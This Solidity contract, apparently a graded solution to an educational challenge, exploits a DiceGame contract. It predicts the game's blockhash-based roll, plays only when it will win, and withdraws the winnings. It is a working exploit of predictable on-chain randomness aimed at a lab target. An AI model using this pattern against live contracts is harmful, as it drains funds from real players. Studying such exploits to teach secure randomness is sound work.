pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    // Errors go here...
    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    // Functions go here...

    function riggedRoll() public {
        uint neededAmount = 0.002 ether;
        if(address(this).balance < neededAmount) revert NotEnoughETH(neededAmount , address(this).balance);

        bytes32 prevHash = blockhash(block.number - 1);
        uint nonce = diceGame.nonce();
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;

        if(roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{value: neededAmount}();
    }

    function withdraw(address _addr , uint256 _amount) public onlyOwner(){

        uint available = address(this).balance;
        if(_amount > available) revert InsufficientBalance(_amount , available);

        (bool success,) = payable(_addr).call{value: _amount}("");
        require(success , "Withdraw Failed");
        
    }
     receive() external payable{
        
    }
}
